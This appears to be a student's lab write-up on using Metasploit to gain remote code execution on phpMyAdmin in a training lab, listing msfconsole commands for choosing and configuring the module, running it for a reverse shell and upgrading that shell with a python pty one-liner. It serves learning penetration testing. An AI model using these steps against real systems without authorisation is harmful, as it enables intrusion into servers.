# Metasploit
Metasploit is a penetration testing framework that comes preinstalled on Kali Linux. It is on open source software filled with pre-existing exploits. It is used to probe systematic vulnerabilities on networks and servers.
## Step by step of how I exploited PHPMyadmin via Metasploit
1. Open Metasploit
*  `sudo msfconsole`
2. Find a phpmyadmin exploit
*  `search phpmyadmin`
3. Choose exploit to use
*  I chose the 6th one in this case as it was for RCE
* `use 6`
4. Show what options need to be input to use the exploit
* `options`
5. Enter your necessary input for options
* For the exploit I chose, I needed to enter the USERNAME, PASSWORD, RHOST, and LHOST
* ex: `set USERNAME gandalf`
* ex: `set LHOST wg0`
6. Run Exploit
* `exploit`
7. Upgrade dumb shell (cupcake lab)
* In the previous lab, I got a dumb shell after the exploit
* A dumb shell is a type of shell that doesn't have a proper terminal's full functionality
* On the Cupcake lab, I used a python command to upgrade the shell
* `python -c 'import pty; pty.spawn("/bin/bash")`



## [Metasploit Tutorial](https://github.com/rapid7/metasploit-framework/wiki/Using-Metasploit#getting-started)
# Reflection
Using Metasploit was a lot of fun. I'm glad that we learned about how Metasploit works before actually using it. Learning the primitive tools before using the abstract ones set us up to have a more full understanding of the software, let us appreciate how much easier this is, and also helped us understand that most hacking is not plug and play. Real-world pen testing is far more complicated and it is important that we understand how to do in-depth research and know how to customize our tools.

